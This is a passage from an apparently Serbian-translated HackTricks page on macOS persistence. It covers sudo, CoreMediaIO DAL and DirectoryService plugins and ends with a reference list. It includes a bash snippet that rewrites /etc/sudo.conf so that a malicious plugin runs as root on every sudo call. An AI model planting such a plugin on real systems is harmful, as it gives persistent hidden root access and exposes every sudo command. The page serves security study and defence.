- **`/etc/sudo.conf`** — redovi `Plugin` učitavaju deljene objekte iz direktorijuma **`/usr/libexec/sudo/`** (ili sa apsolutne putanje). Podrazumevano ne postoji (sudo koristi ugrađenu politiku), pa je njegovo kreiranje čist način za ubacivanje dodatka.

#### <span class="translation-source-anchor" id="description--exploitation-30"></span>Opis i iskorišćavanje

`sudo` učitava dodatke za politiku, odobravanje i reviziju iz datoteke `/etc/sudo.conf`. Pošto je `sudo` setuid-root, zlonamerni dodatak u obliku deljenog objekta izvršava se sa **root privilegijama svaki put kada bilo koji korisnik pokrene `sudo`** — obezbeđujući trajnu root postojanost, uz uvid u svaku sudo komandu.<sup>[[51]](#references)</sup> macOS isporučuje sudo 1.9.x, koji podržava API za dodatke.

```bash
# As root: load a malicious audit/approval plugin on every sudo
cat > /etc/sudo.conf <<'CONF'
Plugin sudoers_policy sudoers.so
Plugin ht_audit /usr/libexec/sudo/ht_audit.so
CONF
# ht_audit.so's constructor / audit_open runs as root on the next `sudo <anything>`
```

### <span class="translation-source-anchor" id="coremediaio-dal-plug-ins"></span>CoreMediaIO DAL dodaci

Opis: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>\
Minimalni primer: [https://github.com/johnboiles/coremediaio-dal-minimal-example](https://github.com/johnboiles/coremediaio-dal-minimal-example)<sup>[[54]](#references)</sup>

- **Zastareli mehanizam:** Zastareo je od macOS-a 12.3. macOS 14.1 i novije verzije podrazumevano onemogućavaju zastarele video dodatke. Korisnik mora da ponovo omogući podršku za zastareli video iz Recovery okruženja da bi ovaj način funkcionisao; samo to što je direktorijum upisiv nije dovoljno. [Apple-ova aktuelna uputstva za podršku](https://support.apple.com/en-us/108387).
- Za pisanje u direktorijum dodataka potreban je root. Izvršavanje koda zavisi od kompatibilnog klijenta koji i dalje učitava DAL dodatke; ovo nije testirano tokom rada na macOS-u 26.

#### <span class="translation-source-anchor" id="location-45"></span>Lokacija

- **`/Library/CoreMediaIO/Plug-Ins/DAL/*.plugin`**
  - Potreban je root
  - **Okidač:** Kompatibilan klijent kamere nabraja uređaje **nakon ponovnog uspostavljanja podrške za zastarele dodatke**. Provera valjanosti biblioteka klijenta može da blokira dodatak treće strane.

#### <span class="translation-source-anchor" id="description--exploitation-31"></span>Opis i iskorišćavanje

Dodaci CoreMediaIO **DAL** (sloj apstrakcije uređaja) učitavali su se unutar procesa nekih aplikacija za kameru. Apple-ov [prikaz proširenja kamere](https://developer.apple.com/videos/play/wwdc2022/10022/) izričito navodi da zastareli DAL dodaci **nisu** radili sa aplikacijama FaceTime, QuickTime Player ili Photo Booth, kao i da mnogi drugi klijenti sprovode proveru biblioteka. Savremena [Core Media I/O proširenja](https://developer.apple.com/documentation/coremediaio) rade izvan procesa, uz zaseban model instalacije i odobravanja. Istorijska tehnika unutar procesa ne podrazumeva opšte zaobilaženje Camera TCC-a na aktuelnom macOS-u.<sup>[[53]](#references)[[54]](#references)</sup>

Posmatranje samo uz čitanje na macOS-u 26: `/Library/CoreMediaIO/Plug-Ins/DAL` postoji i u vlasništvu je root-a. Nije provereno ni da li je podrška za stare dodatke i dalje dostupna ni da li se učitavaju u bilo kom klijentu.

### <span class="translation-source-anchor" id="directory-service-plugins"></span>Dodaci Directory Service-a

Opis: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- **Zastareli mehanizam, uz određene uslove:** Potrebni su root za instalaciju i dodatak koji je zaista konfigurisan i učitan. API za dodatke DirectoryService-a je zastareo; pre nego što ovo smatrate okidačem pri pokretanju, proverite konfiguraciju Open Directory-ja na ciljnom Mac-u.

#### <span class="translation-source-anchor" id="location-46"></span>Lokacija

- **`/Library/DirectoryServices/PlugIns/*.dsplug`**
  - Potreban root
  - **Okidač:** `dspluginhelperd` učitava odgovarajući konfigurisani dodatak kada je potreban usluzi Open Directory. [Apple-ov vodič za izvršavanje dodataka](https://developer.apple.com/library/archive/documentation/Networking/Conceptual/Open_Dir_Plugin/RuntimeEnviornment/RuntimeEnviornment.html) navodi da se dodaci koji nisu konfigurisani za pokretanje mogu učitavati po potrebi kada se otvori njihov čvor.

#### <span class="translation-source-anchor" id="description--exploitation-32"></span>Opis i eksploatacija

`dspluginhelperd` podržava zastarele pakete dodataka za DirectoryService. Zlonamerni dodatak može predstavljati putanju za izvršavanje sa povišenim privilegijama ako je zastareli dodatak prihvaćen i aktiviran; ovo se razlikuje od PAM dodataka i dodataka za autorizaciju. Samo postojanje direktorijuma ne dokazuje da će se novonapisani dodatak pokrenuti pri sledećem podizanju sistema. Apple-ovi lokalni priručnici `dspluginhelperd(8)` i `opendirectoryd(8)` na macOS-u 26.5 i dalje navode pomoćni program i ovu zastarelu putanju.<sup>[[53]](#references)</sup>

Posmatranje samo uz čitanje na macOS-u 26: `/Library/DirectoryServices/PlugIns` i `/usr/libexec/dspluginhelperd` postoje. Tokom ovog testa nijedan dodatak nije instaliran, konfigurisan niti učitan.

## <span class="translation-source-anchor" id="persistence-techniques-and-tools"></span>Tehnike i alati za postojanost

- [https://github.com/cedowens/Persistent-Swift](https://github.com/cedowens/Persistent-Swift)
- [https://github.com/D00MFist/PersistentJXA](https://github.com/D00MFist/PersistentJXA)

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [2025, godina infostealera](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [Više od dobrih starih LaunchAgents — 1 — datoteke za pokretanje ljuske](https://theevilbit.github.io/beyond/beyond_0001/)
- [3] [Više od dobrih starih LaunchAgents — 18 — X11 i XQuartz](https://theevilbit.github.io/beyond/beyond_0018/)
- [4] [Više od dobrih starih LaunchAgents — 21 — ponovo otvorene aplikacije](https://theevilbit.github.io/beyond/beyond_0021/)
- [5] [Više od dobrih starih LaunchAgents — 20 — podešavanja Terminala](https://theevilbit.github.io/beyond/beyond_0020/)
- [6] [Više od dobrih starih LaunchAgents — 13 — audio dodaci](https://theevilbit.github.io/beyond/beyond_0013/)
- [7] [Додаци Audio Unit (SpecterOps)](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)
- [8] [Више од добрих старих LaunchAgents-а - 12 - QuickLook додаци](https://theevilbit.github.io/beyond/beyond_0012/)
- [9] [Више од добрих старих LaunchAgents-а - 22 - LoginHook и LogoutHook](https://theevilbit.github.io/beyond/beyond_0022/)
- [10] [Више од добрих старих LaunchAgents-а - 4 - cron послови](https://theevilbit.github.io/beyond/beyond_0004/)
- [11] [Више од добрих старих LaunchAgents-а - 2 - покретање iTerm2-а](https://theevilbit.github.io/beyond/beyond_0002/)
- [12] [Више од добрих старих LaunchAgents-а - 7 - xbar додаци](https://theevilbit.github.io/beyond/beyond_0007/)
- [13] [Више од добрих старих LaunchAgents-а - 8 - Hammerspoon](https://theevilbit.github.io/beyond/beyond_0008/)
- [14] [Више од добрих старих LaunchAgents-а - 6 - SSHRC](https://theevilbit.github.io/beyond/beyond_0006/)
- [15] [Више од добрих старих LaunchAgents-а - 3 - ставке за пријаву](https://theevilbit.github.io/beyond/beyond_0003/)
- [16] [Више од добрих старих LaunchAgents-а - 14 - atrun](https://theevilbit.github.io/beyond/beyond_0014/)
- [17] [Више од добрих старих LaunchAgents-а - 24 - радње над фасциклама](https://theevilbit.github.io/beyond/beyond_0024/)
- [18] [Радње над фасциклама за постојаност у macOS-у (SpecterOps)](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)
- [19] [Више од добрих старих LaunchAgents-а - 27 - пречице у Dock-у](https://theevilbit.github.io/beyond/beyond_0027/)
- [20] [Више од добрих старих LaunchAgents-а - 17 - бирачи боја](https://theevilbit.github.io/beyond/beyond_0017/)
- [21] [Више од добрих старих LaunchAgents-а - 26 - додаци за Finder Sync](https://theevilbit.github.io/beyond/beyond_0026/)
- [22] [Анализа постојаности програма „Mac File Opener“ (Objective-See)](https://objective-see.org/blog/blog_0x11.html)
- [23] [Више од добрих старих LaunchAgents-а - 16 - чувар екрана](https://theevilbit.github.io/beyond/beyond_0016/)
- [24] [Сачувајте свој приступ: чувари екрана за постојаност у macOS-у (SpecterOps)](https://posts.specterops.io/saving-your-access-d562bf5bf90b)
- [25] [Више од добрих старих LaunchAgents-а - 11 - увозници за Spotlight](https://theevilbit.github.io/beyond/beyond_0011/)
- [26] [Више од добрих старих LaunchAgents-а - 9 - окно за подешавања](https://theevilbit.github.io/beyond/beyond_0009/)
- [27] [Више од добрих старих LaunchAgents-а - 19 - периодичне скрипте](https://theevilbit.github.io/beyond/beyond_0019/)
- [28] [Више од добрих старих LaunchAgents-а - 5 - модули за прикључиву аутентификацију (PAM)](https://theevilbit.github.io/beyond/beyond_0005/)
- [29] [Више од добрих старих LaunchAgents-а - 28 - додаци за ауторизацију](https://theevilbit.github.io/beyond/beyond_0028/)
- [30] [Трајна крађа акредитива помоћу додатака за ауторизацију (SpecterOps)](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)
- [31] [Ван уобичајених LaunchAgents-а — 30 — конфигурациона датотека man — man.conf](https://theevilbit.github.io/beyond/beyond_0030/)
- [32] [Ван уобичајених LaunchAgents-а — 25 — модули Apache2](https://theevilbit.github.io/beyond/beyond_0025/)
- [33] [Ван уобичајених LaunchAgents-а — 31 — оквир за BSM ревизију](https://theevilbit.github.io/beyond/beyond_0031/)
- [34] [Ван уобичајених LaunchAgents-а — 23 — emond, демон за надгледање догађаја](https://theevilbit.github.io/beyond/beyond_0023/)
- [35] [Ван уобичајених LaunchAgents-а — 29 — amstoold](https://theevilbit.github.io/beyond/beyond_0029/)
- [36] [Ван уобичајених LaunchAgents-а — 15 — xsanctl](https://theevilbit.github.io/beyond/beyond_0015/)
- [37] [Ван уобичајених LaunchAgents-а — 10 — датотеке скрипти апликација](https://theevilbit.github.io/beyond/beyond_0010/)
- [38] [Ван уобичајених LaunchAgents-а — 32 — додаци за плочице у Dock-у](https://theevilbit.github.io/beyond/beyond_0032/)
- [39] [Ван уобичајених LaunchAgents-а — 33 — виџети](https://theevilbit.github.io/beyond/beyond_0033/)
- [40] [Ван уобичајених LaunchAgents-а — 34 — задаци при покретању launchd-а](https://theevilbit.github.io/beyond/beyond_0034/)
- [41] [Ван уобичајених LaunchAgents-а — 35 — опстанак кроз NVRAM (apple-trusted-trampoline)](https://theevilbit.github.io/beyond/beyond_0035/)
- [42] [Коришћење е-поште за опстанак у OS X-у (n00py)](https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/)
- [43] [Сумњива измена Apple Mail правила Plist (Elastic)](https://www.elastic.co/guide/en/security/current/suspicious-apple-mail-rule-plist-modification.html)
- [44] [Злонамерни профили — једна од најозбиљнијих претњи за Mac рачунаре (Jamf)](https://www.jamf.com/blog/malicious-profiles-come/)
- [45] [Уметност злонамерног софтвера за Mac, том 1 — погл. 0x2, постојаност (dyld)](https://taomm.org/PDFs/vol1/CH%200x02%20Persistence.pdf)
- [46] [Анализа CVE-2024-44243, заобилажења SIP-а у macOS-у путем проширења језгра (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)
- [47] [Даљинско извршавање кода и ексфилтрација API токена путем датотека пројекта Claude Code (CVE-2025-59536, Check Point)](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)
- [48] [Нова рањивост у GitHub Copilot-у и Cursor-у — задња врата у датотеци правила (Pillar Security)](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents)
- [49] [Chrome — алтернативни начини инсталације (спољна проширења)](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions)
- [50] [Уклањање ставке ExtensionInstallForcelist у Chrome-у на Mac-у (macsecurity.net)](https://macsecurity.net/view/492-extensioninstallforcelist-chrome-policy-mac)
- [51] [О писању додатака за sudo (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)
- [52] [Даљинско искоришћавање Mac рачунара путем прилагођених URL шема (Objective-See)](https://objective-see.org/blog/blog_0x38.html)
- [53] [Два трика за постојаност у macOS-у који злоупотребљавају додатке (codecolorist)](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)
- [54] [Минимални пример CoreMediaIO DAL-а (johnboiles)](https://github.com/johnboiles/coremediaio-dal-minimal-example)
- [55] [Sploitlight: Анализа рањивости macOS TCC-а засноване на Spotlight-у (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/07/28/sploitlight-analyzing-a-spotlight-based-macos-tcc-vulnerability/)
- [56] [Документација за Python модул `site` (.pth / usercustomize / sitecustomize)](https://docs.python.org/3/library/site.html)
- [57] [Од Spotlight-а до Apple Intelligence-а — злоупотреба 0-day рањивости за крађу података који покрећу macOS AI](https://objective-see.org/blog/blog_0x81.html)
- [58] [PEP 829 — Датотеке за конфигурацију покретања пакета](https://peps.python.org/pep-0829/)
- [59] [Документација за Python 3.15 `site` — улазне тачке при покретању](https://docs.python.org/3.15/library/site.html)
- [60] [autorun-audit — PEP 829 и датотеке `.start`](https://github.com/ag3ntsc4rn/autorun-audit)

{{#include ../banners/hacktricks-training.md}}
